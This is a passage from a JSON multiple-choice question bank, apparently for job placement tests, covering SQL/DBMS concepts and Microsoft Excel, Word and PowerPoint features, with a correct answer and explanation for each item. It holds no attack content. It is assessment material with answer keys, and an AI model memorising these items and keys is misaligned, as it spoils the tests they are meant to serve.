        "text": "Secondary Key"
      },
      {
        "id": "D",
        "text": "Composite Key"
      }
    ],
    "correctOption": "B",
    "explanation": "A Candidate Key is a minimal superkey that uniquely identifies tuples in a relation.",
    "keyTakeaway": "Candidate Keys are minimal superkeys.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q195"
    ]
  },
  {
    "id": 196,
    "topic": "SQL & DBMS",
    "subtopic": "Key Definitions",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q196): Composite Key definition",
    "question": "A primary key composed of two or more columns combined together to uniquely identify a record is a:",
    "options": [
      {
        "id": "A",
        "text": "Foreign Key"
      },
      {
        "id": "B",
        "text": "Composite Key"
      },
      {
        "id": "C",
        "text": "Surrogate Key"
      },
      {
        "id": "D",
        "text": "Natural Key"
      }
    ],
    "correctOption": "B",
    "explanation": "A Composite Key consists of two or more columns that together form a unique identifier.",
    "keyTakeaway": "Composite Keys combine multiple columns for uniqueness.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q196"
    ]
  },
  {
    "id": 197,
    "topic": "SQL & DBMS",
    "subtopic": "Joins",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q197): Matching records only",
    "question": "Which join returns only rows where matching values exist in both the left and right tables?",
    "options": [
      {
        "id": "A",
        "text": "INNER JOIN"
      },
      {
        "id": "B",
        "text": "LEFT JOIN"
      },
      {
        "id": "C",
        "text": "RIGHT JOIN"
      },
      {
        "id": "D",
        "text": "FULL OUTER JOIN"
      }
    ],
    "correctOption": "A",
    "explanation": "INNER JOIN returns records where the join predicate matches in both tables.",
    "keyTakeaway": "INNER JOIN returns only matching rows from both tables.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q197"
    ]
  },
  {
    "id": 198,
    "topic": "SQL & DBMS",
    "subtopic": "Joins",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q198): Right table preservation",
    "question": "Which join returns all rows from the right table and matched rows from the left table?",
    "options": [
      {
        "id": "A",
        "text": "LEFT JOIN"
      },
      {
        "id": "B",
        "text": "RIGHT JOIN"
      },
      {
        "id": "C",
        "text": "INNER JOIN"
      },
      {
        "id": "D",
        "text": "CROSS JOIN"
      }
    ],
    "correctOption": "B",
    "explanation": "RIGHT JOIN returns all rows from the right table, filling NULLs for unmatched left rows.",
    "keyTakeaway": "RIGHT JOIN preserves all right-side table rows.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q198"
    ]
  },
  {
    "id": 199,
    "topic": "SQL & DBMS",
    "subtopic": "Normalization",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q199): First Normal Form atomic values",
    "question": "What is the primary requirement of First Normal Form (1NF)?",
    "options": [
      {
        "id": "A",
        "text": "Every attribute must contain atomic, indivisible values with no repeating groups"
      },
      {
        "id": "B",
        "text": "No partial dependencies"
      },
      {
        "id": "C",
        "text": "No transitive dependencies"
      },
      {
        "id": "D",
        "text": "Every determinant must be a candidate key"
      }
    ],
    "correctOption": "A",
    "explanation": "1NF requires each column to hold atomic (single-valued) data with no multi-valued sets.",
    "keyTakeaway": "1NF enforces atomicity of all column attributes.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q199"
    ]
  },
  {
    "id": 200,
    "topic": "SQL & DBMS",
    "subtopic": "Automated Events",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q200): Database Triggers",
    "question": "A stored database program that automatically executes in response to INSERT, UPDATE, or DELETE events is a:",
    "options": [
      {
        "id": "A",
        "text": "Stored Procedure"
      },
      {
        "id": "B",
        "text": "Trigger"
      },
      {
        "id": "C",
        "text": "View"
      },
      {
        "id": "D",
        "text": "Cursor"
      }
    ],
    "correctOption": "B",
    "explanation": "A Trigger is an automated routine that executes when specified DML events occur.",
    "keyTakeaway": "Triggers fire automatically on data modification events.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q200"
    ]
  },
  {
    "id": 201,
    "topic": "MS Office & Excel",
    "subtopic": "Lookup Error",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q201): VLOOKUP missing exact match",
    "question": "What error code will Excel display when VLOOKUP cannot locate the lookup value in an exact match search?",
    "options": [
      {
        "id": "A",
        "text": "#VALUE!"
      },
      {
        "id": "B",
        "text": "#N/A"
      },
      {
        "id": "C",
        "text": "#REF!"
      },
      {
        "id": "D",
        "text": "#NAME?"
      }
    ],
    "correctOption": "B",
    "explanation": "#N/A indicates 'Not Available' when a lookup value is not found.",
    "keyTakeaway": "#N/A means lookup value was not found.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q201"
    ]
  },
  {
    "id": 202,
    "topic": "MS Office & Excel",
    "subtopic": "Cell Referencing",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q202): Fixed row and column",
    "question": "What type of cell reference is '$B$1' where both column and row are locked?",
    "options": [
      {
        "id": "A",
        "text": "Relative Reference"
      },
      {
        "id": "B",
        "text": "Absolute Reference"
      },
      {
        "id": "C",
        "text": "Mixed Reference"
      },
      {
        "id": "D",
        "text": "Circular Reference"
      }
    ],
    "correctOption": "B",
    "explanation": "$B$1 is an Absolute Reference that does not shift when copied.",
    "keyTakeaway": "$B$1 locks both column and row.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q202"
    ]
  },
  {
    "id": 203,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q203): Toggling reference mode",
    "question": "Which function key toggles between absolute and relative cell referencing styles in Excel formulas?",
    "options": [
      {
        "id": "A",
        "text": "F2"
      },
      {
        "id": "B",
        "text": "F4"
      },
      {
        "id": "C",
        "text": "F9"
      },
      {
        "id": "D",
        "text": "F12"
      }
    ],
    "correctOption": "B",
    "explanation": "F4 cycles through relative, absolute, and mixed referencing modes.",
    "keyTakeaway": "F4 toggles dollar sign referencing.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q203"
    ]
  },
  {
    "id": 204,
    "topic": "MS Office & Excel",
    "subtopic": "Data Summarization",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q204): Dynamic cross-tab reporting",
    "question": "Which Excel feature is best suited for multidimensional data summarization without writing formulas?",
    "options": [
      {
        "id": "A",
        "text": "Consolidate Sheets"
      },
      {
        "id": "B",
        "text": "Pivot Table"
      },
      {
        "id": "C",
        "text": "Goal Seek"
      },
      {
        "id": "D",
        "text": "Data Validation"
      }
    ],
    "correctOption": "B",
    "explanation": "Pivot Tables summarize, aggregate, and slice large data effortlessly.",
    "keyTakeaway": "Pivot Tables are Excel's core tool for data summarization.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q204"
    ]
  },
  {
    "id": 205,
    "topic": "MS Office & Excel",
    "subtopic": "Reference Error",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q205): Deleted referenced column",
    "question": "Which error appears when a formula references a cell or column that has been deleted?",
    "options": [
      {
        "id": "A",
        "text": "#NULL!"
      },
      {
        "id": "B",
        "text": "#REF!"
      },
      {
        "id": "C",
        "text": "#NAME?"
      },
      {
        "id": "D",
        "text": "#NUM!"
      }
    ],
    "correctOption": "B",
    "explanation": "#REF! indicates an invalid cell reference due to deleted cells or ranges.",
    "keyTakeaway": "#REF! means referenced cells were deleted.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q205"
    ]
  },
  {
    "id": 206,
    "topic": "MS Office & Excel",
    "subtopic": "VLOOKUP Direction",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q206): Looking up values to the left",
    "question": "Why does standard VLOOKUP fail when trying to retrieve data located to the left of the lookup column?",
    "options": [
      {
        "id": "A",
        "text": "VLOOKUP only searches numbers"
      },
      {
        "id": "B",
        "text": "VLOOKUP can only search from left to right"
      },
      {
        "id": "C",
        "text": "VLOOKUP requires descending sort"
      },
      {
        "id": "D",
        "text": "VLOOKUP only supports 2 columns"
      }
    ],
    "correctOption": "B",
    "explanation": "VLOOKUP searches left-to-right only. Use XLOOKUP or INDEX/MATCH for leftward lookups.",
    "keyTakeaway": "VLOOKUP cannot search to the left of the key column.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q206"
    ]
  },
  {
    "id": 207,
    "topic": "MS Office & Excel",
    "subtopic": "Multi-Condition Sum",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q207): Summing with multiple criteria",
    "question": "Which formula sums values based on multiple independent criteria in Excel?",
    "options": [
      {
        "id": "A",
        "text": "SUMIF"
      },
      {
        "id": "B",
        "text": "SUMIFS"
      },
      {
        "id": "C",
        "text": "COUNTIFS"
      },
      {
        "id": "D",
        "text": "TOTALIF"
      }
    ],
    "correctOption": "B",
    "explanation": "SUMIFS supports multiple criteria ranges for conditional sums.",
    "keyTakeaway": "SUMIFS sums based on multiple criteria.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q207"
    ]
  },
  {
    "id": 208,
    "topic": "MS Office & Excel",
    "subtopic": "Display Codes",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q208): Column too narrow display",
    "question": "What does the '######' symbol indicate in an Excel cell?",
    "options": [
      {
        "id": "A",
        "text": "Formula syntax error"
      },
      {
        "id": "B",
        "text": "Column is too narrow to display the formatted number or date"
      },
      {
        "id": "C",
        "text": "Cell is locked"
      },
      {
        "id": "D",
        "text": "Invalid binary encoding"
      }
    ],
    "correctOption": "B",
    "explanation": "###### appears when the cell column width is too narrow for the formatted content.",
    "keyTakeaway": "###### indicates column width needs widening.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q208"
    ]
  },
  {
    "id": 209,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q209): Toggling filter dropdowns",
    "question": "Which keyboard shortcut toggles AutoFilter drop-downs on and off in Excel?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + F"
      },
      {
        "id": "B",
        "text": "Ctrl + Shift + L"
      },
      {
        "id": "C",
        "text": "Alt + F4"
      },
      {
        "id": "D",
        "text": "Ctrl + Alt + V"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + Shift + L toggles AutoFilter drop-down arrows.",
    "keyTakeaway": "Ctrl + Shift + L toggles AutoFilters.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q209"
    ]
  },
  {
    "id": 210,
    "topic": "MS Office & Excel",
    "subtopic": "Visuals",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q210): Dynamic rule-based styling",
    "question": "Which feature automatically applies fill colors and icons to cells based on specified values or rules?",
    "options": [
      {
        "id": "A",
        "text": "Format Painter"
      },
      {
        "id": "B",
        "text": "Conditional Formatting"
      },
      {
        "id": "C",
        "text": "Data Validation"
      },
      {
        "id": "D",
        "text": "Goal Seek"
      }
    ],
    "correctOption": "B",
    "explanation": "Conditional Formatting dynamically changes formatting based on cell rules.",
    "keyTakeaway": "Conditional Formatting applies styles dynamically based on rules.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q210"
    ]
  },
  {
    "id": 211,
    "topic": "MS Office & Excel",
    "subtopic": "Text Functions",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q211): Left character extraction",
    "question": "Which Excel function extracts a specified number of characters from the start of a text string?",
    "options": [
      {
        "id": "A",
        "text": "LEFT"
      },
      {
        "id": "B",
        "text": "RIGHT"
      },
      {
        "id": "C",
        "text": "MID"
      },
      {
        "id": "D",
        "text": "SUBSTRING"
      }
    ],
    "correctOption": "A",
    "explanation": "LEFT(text, num_chars) extracts characters from the start of a string.",
    "keyTakeaway": "LEFT extracts characters from the beginning of text.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q211"
    ]
  },
  {
    "id": 212,
    "topic": "MS Office & Excel",
    "subtopic": "Text Functions",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q212): Right character extraction",
    "question": "Which Excel function extracts characters from the end of a text string?",
    "options": [
      {
        "id": "A",
        "text": "LEFT"
      },
      {
        "id": "B",
        "text": "RIGHT"
      },
      {
        "id": "C",
        "text": "MID"
      },
      {
        "id": "D",
        "text": "END"
      }
    ],
    "correctOption": "B",
    "explanation": "RIGHT(text, num_chars) extracts characters from the end of a string.",
    "keyTakeaway": "RIGHT extracts characters from the end of text.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q212"
    ]
  },
  {
    "id": 213,
    "topic": "MS Office & Excel",
    "subtopic": "Text Functions",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q213): Middle character extraction",
    "question": "Which Excel function extracts characters from the middle of a text string starting at a specified position?",
    "options": [
      {
        "id": "A",
        "text": "LEFT"
      },
      {
        "id": "B",
        "text": "RIGHT"
      },
      {
        "id": "C",
        "text": "MID"
      },
      {
        "id": "D",
        "text": "SUBSTR"
      }
    ],
    "correctOption": "C",
    "explanation": "MID(text, start_num, num_chars) extracts characters from any middle position.",
    "keyTakeaway": "MID extracts text from the middle.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q213"
    ]
  },
  {
    "id": 214,
    "topic": "MS Office & Excel",
    "subtopic": "Text Concatenation",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q214): Joining text strings",
    "question": "Which function or operator combines multiple text strings into one continuous string in Excel?",
    "options": [
      {
        "id": "A",
        "text": "CONCATENATE / &"
      },
      {
        "id": "B",
        "text": "MERGE()"
      },
      {
        "id": "C",
        "text": "UNION()"
      },
      {
        "id": "D",
        "text": "JOIN_TEXT()"
      }
    ],
    "correctOption": "A",
    "explanation": "CONCATENATE, CONCAT, TEXTJOIN, or the '&' operator joins strings together.",
    "keyTakeaway": "& or CONCATENATE merges strings together.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q214"
    ]
  },
  {
    "id": 215,
    "topic": "MS Office & Excel",
    "subtopic": "Date Functions",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q215): Current date and time",
    "question": "Which Excel function returns both the current date and current time updated dynamically?",
    "options": [
      {
        "id": "A",
        "text": "TODAY()"
      },
      {
        "id": "B",
        "text": "NOW()"
      },
      {
        "id": "C",
        "text": "DATETIME()"
      },
      {
        "id": "D",
        "text": "CURRENT()"
      }
    ],
    "correctOption": "B",
    "explanation": "NOW() returns date and time; TODAY() returns date only.",
    "keyTakeaway": "NOW() returns current date and time.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q215"
    ]
  },
  {
    "id": 216,
    "topic": "MS Office & Excel",
    "subtopic": "Date Functions",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q216): Current date only",
    "question": "Which Excel function returns the current system date without time?",
    "options": [
      {
        "id": "A",
        "text": "TODAY()"
      },
      {
        "id": "B",
        "text": "NOW()"
      },
      {
        "id": "C",
        "text": "DATE()"
      },
      {
        "id": "D",
        "text": "SYSTEM_DATE()"
      }
    ],
    "correctOption": "A",
    "explanation": "TODAY() returns the current date only.",
    "keyTakeaway": "TODAY() returns date without time.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q216"
    ]
  },
  {
    "id": 217,
    "topic": "MS Office & Excel",
    "subtopic": "Paste Special",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q217): Converting formulas to static values",
    "question": "Which command replaces live formulas with their evaluated static results?",
    "options": [
      {
        "id": "A",
        "text": "Paste Values"
      },
      {
        "id": "B",
        "text": "Paste Formats"
      },
      {
        "id": "C",
        "text": "Paste Transpose"
      },
      {
        "id": "D",
        "text": "Paste Validation"
      }
    ],
    "correctOption": "A",
    "explanation": "Paste Values replaces formulas with static evaluated numbers.",
    "keyTakeaway": "Paste Values removes formulas and keeps results.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q217"
    ]
  },
  {
    "id": 218,
    "topic": "MS Office & Excel",
    "subtopic": "Paste Special",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q218): Swapping rows and columns",
    "question": "Which command converts vertical data columns into horizontal rows and vice versa?",
    "options": [
      {
        "id": "A",
        "text": "Invert"
      },
      {
        "id": "B",
        "text": "Transpose"
      },
      {
        "id": "C",
        "text": "Flip"
      },
      {
        "id": "D",
        "text": "Rotate"
      }
    ],
    "correctOption": "B",
    "explanation": "Transpose swaps rows and columns in Excel.",
    "keyTakeaway": "Transpose swaps orientation between rows and columns.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q218"
    ]
  },
  {
    "id": 219,
    "topic": "MS Office & Excel",
    "subtopic": "PowerPoint",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q219): Starting presentation from start",
    "question": "Which function key starts a slide show from the very first slide in PowerPoint?",
    "options": [
      {
        "id": "A",
        "text": "F5"
      },
      {
        "id": "B",
        "text": "Shift + F5"
      },
      {
        "id": "C",
        "text": "F7"
      },
      {
        "id": "D",
        "text": "Ctrl + F5"
      }
    ],
    "correctOption": "A",
    "explanation": "F5 starts presentation from Slide 1; Shift + F5 starts from current slide.",
    "keyTakeaway": "F5 starts PowerPoint from Slide 1.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q219"
    ]
  },
  {
    "id": 220,
    "topic": "MS Office & Excel",
    "subtopic": "PowerPoint",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q220): Starting presentation from current slide",
    "question": "Which shortcut starts a slide show from the currently selected slide in PowerPoint?",
    "options": [
      {
        "id": "A",
        "text": "F5"
      },
      {
        "id": "B",
        "text": "Shift + F5"
      },
      {
        "id": "C",
        "text": "Ctrl + F5"
      },
      {
        "id": "D",
        "text": "Alt + F5"
      }
    ],
    "correctOption": "B",
    "explanation": "Shift + F5 starts from the current active slide.",
    "keyTakeaway": "Shift + F5 launches slideshow from active slide.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q220"
    ]
  },
  {
    "id": 221,
    "topic": "MS Office & Excel",
    "subtopic": "Word",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q221): Batch document personalization",
    "question": "Which feature in Microsoft Word creates personalized letters or envelopes for hundreds of contacts from an Excel spreadsheet?",
    "options": [
      {
        "id": "A",
        "text": "Mail Merge"
      },
      {
        "id": "B",
        "text": "AutoCorrect"
      },
      {
        "id": "C",
        "text": "Track Changes"
      },
      {
        "id": "D",
        "text": "WordArt"
      }
    ],
    "correctOption": "A",
    "explanation": "Mail Merge connects Word documents with Excel lists for batch personalization.",
    "keyTakeaway": "Mail Merge connects Word with Excel recipient lists.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q221"
    ]
  },
  {
    "id": 222,
    "topic": "MS Office & Excel",
    "subtopic": "Error Codes",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q222): Division by zero",
    "question": "Which error appears when a formula attempts to divide a number by zero or an empty cell?",
    "options": [
      {
        "id": "A",
        "text": "#NULL!"
      },
      {
        "id": "B",
        "text": "#DIV/0!"
      },
      {
        "id": "C",
        "text": "#VALUE!"
      },
      {
        "id": "D",
        "text": "#NUM!"
      }
    ],
    "correctOption": "B",
    "explanation": "#DIV/0! occurs when a formula attempts division by zero.",
    "keyTakeaway": "#DIV/0! represents division by zero.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q222"
    ]
  },
  {
    "id": 223,
    "topic": "MS Office & Excel",
    "subtopic": "Error Codes",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q223): Data type mismatch",
    "question": "Which error occurs when a formula expects a number but finds text in the referenced cell?",
    "options": [
      {
        "id": "A",
        "text": "#VALUE!"
      },
      {
        "id": "B",
        "text": "#N/A"
      },
      {
        "id": "C",
        "text": "#REF!"
      },
      {
        "id": "D",
        "text": "#NULL!"
      }
    ],
    "correctOption": "A",
    "explanation": "#VALUE! indicates a data type mismatch (e.g. adding text to a number).",
    "keyTakeaway": "#VALUE! means wrong operand or data type.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q223"
    ]
  },
  {
    "id": 224,
    "topic": "MS Office & Excel",
    "subtopic": "Error Codes",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q224): Formula name misspelling",
    "question": "Which error appears when Excel does not recognize text in a formula (such as typing =SUMM instead of =SUM)?",
    "options": [
      {
        "id": "A",
        "text": "#NAME?"
      },
      {
        "id": "B",
        "text": "#VALUE!"
      },
      {
        "id": "C",
        "text": "#REF!"
      },
      {
        "id": "D",
        "text": "#N/A"
      }
    ],
    "correctOption": "A",
    "explanation": "#NAME? indicates an unrecognized formula name or unquoted text string.",
    "keyTakeaway": "#NAME? means formula name is misspelled or invalid.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q224"
    ]
  },
  {
    "id": 225,
    "topic": "MS Office & Excel",
    "subtopic": "Counting",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q225): Counting non-blank cells",
    "question": "Which Excel function counts all cells containing numbers, text, errors, or booleans (any non-blank cell)?",
    "options": [
      {
        "id": "A",
        "text": "COUNT"
      },
      {
        "id": "B",
        "text": "COUNTA"
      },
      {
        "id": "C",
        "text": "COUNTBLANK"
      },
      {
        "id": "D",
        "text": "COUNTIF"
      }
    ],
    "correctOption": "B",
    "explanation": "COUNTA counts all non-empty cells.",
    "keyTakeaway": "COUNTA counts all non-empty cells.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q225"
    ]
  },
  {
    "id": 226,
    "topic": "MS Office & Excel",
    "subtopic": "Counting",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q226): Counting numbers only",
    "question": "Which Excel function counts only cells that contain numeric values?",
    "options": [
      {
        "id": "A",
        "text": "COUNT"
      },
      {
        "id": "B",
        "text": "COUNTA"
      },
      {
        "id": "C",
        "text": "COUNTNUM"
      },
      {
        "id": "D",
        "text": "NUMBERS"
      }
    ],
    "correctOption": "A",
    "explanation": "COUNT counts only cells with numeric values.",
    "keyTakeaway": "COUNT only counts numbers.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q226"
    ]
  },
  {
    "id": 227,
    "topic": "MS Office & Excel",
    "subtopic": "Counting",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q227): Single condition count",
    "question": "Which function counts cells in a range that meet a single specified condition?",
    "options": [
      {
        "id": "A",
        "text": "COUNT"
      },
      {
        "id": "B",
        "text": "COUNTIF"
      },
      {
        "id": "C",
        "text": "COUNTIFS"
      },
      {
        "id": "D",
        "text": "COUNTA"
      }
    ],
    "correctOption": "B",
    "explanation": "COUNTIF counts cells satisfying one condition.",
    "keyTakeaway": "COUNTIF counts matches for a single condition.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q227"
    ]
  },
  {
    "id": 228,
    "topic": "MS Office & Excel",
    "subtopic": "Counting",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q228): Multiple condition count",
    "question": "Which function counts cells that satisfy multiple criteria across different ranges?",
    "options": [
      {
        "id": "A",
        "text": "COUNTIF"
      },
      {
        "id": "B",
        "text": "COUNTIFS"
      },
      {
        "id": "C",
        "text": "COUNTMULTI"
      },
      {
        "id": "D",
        "text": "TOTALIF"
      }
    ],
    "correctOption": "B",
    "explanation": "COUNTIFS evaluates multiple criteria across ranges.",
    "keyTakeaway": "COUNTIFS counts matching multiple criteria.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q228"
    ]
  },
  {
    "id": 229,
    "topic": "MS Office & Excel",
    "subtopic": "Averaging",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q229): Conditional average",
    "question": "Which function calculates the average of cells that meet multiple specified criteria?",
    "options": [
      {
        "id": "A",
        "text": "AVG()"
      },
      {
        "id": "B",
        "text": "AVERAGEIFS()"
      },
      {
        "id": "C",
        "text": "MEANIFS()"
      },
      {
        "id": "D",
        "text": "SUMIFS()"
      }
    ],
    "correctOption": "B",
    "explanation": "AVERAGEIFS calculates the average for cells matching multiple criteria.",
    "keyTakeaway": "AVERAGEIFS averages cells meeting multiple conditions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q229"
    ]
  },
  {
    "id": 230,
    "topic": "MS Office & Excel",
    "subtopic": "Validation",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q230): Dropdown selection lists",
    "question": "Which Excel feature creates interactive drop-down selection lists in worksheet cells to restrict user inputs?",
    "options": [
      {
        "id": "A",
        "text": "Conditional Formatting"
      },
      {
        "id": "B",
        "text": "Data Validation"
      },
      {
        "id": "C",
        "text": "Pivot Table"
      },
      {
        "id": "D",
        "text": "Text to Columns"
      }
    ],
    "correctOption": "B",
    "explanation": "Data Validation allows creating dropdown menus and setting input constraints.",
    "keyTakeaway": "Data Validation creates dropdown lists and restricts cell input.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q230"
    ]
  },
  {
    "id": 231,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q231): Find and Replace dialog",
    "question": "Which keyboard shortcut opens the Find and Replace dialog directly in Excel and Word?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + F"
      },
      {
        "id": "B",
        "text": "Ctrl + H"
      },
      {
        "id": "C",
        "text": "Ctrl + R"
      },
      {
        "id": "D",
        "text": "Ctrl + G"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + H opens the Find and Replace dialog.",
    "keyTakeaway": "Ctrl + H opens Find and Replace.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q231"
    ]
  },
  {
    "id": 232,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q232): Find dialog",
    "question": "Which keyboard shortcut opens the standard Find dialog in Microsoft Office applications?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + F"
      },
      {
        "id": "B",
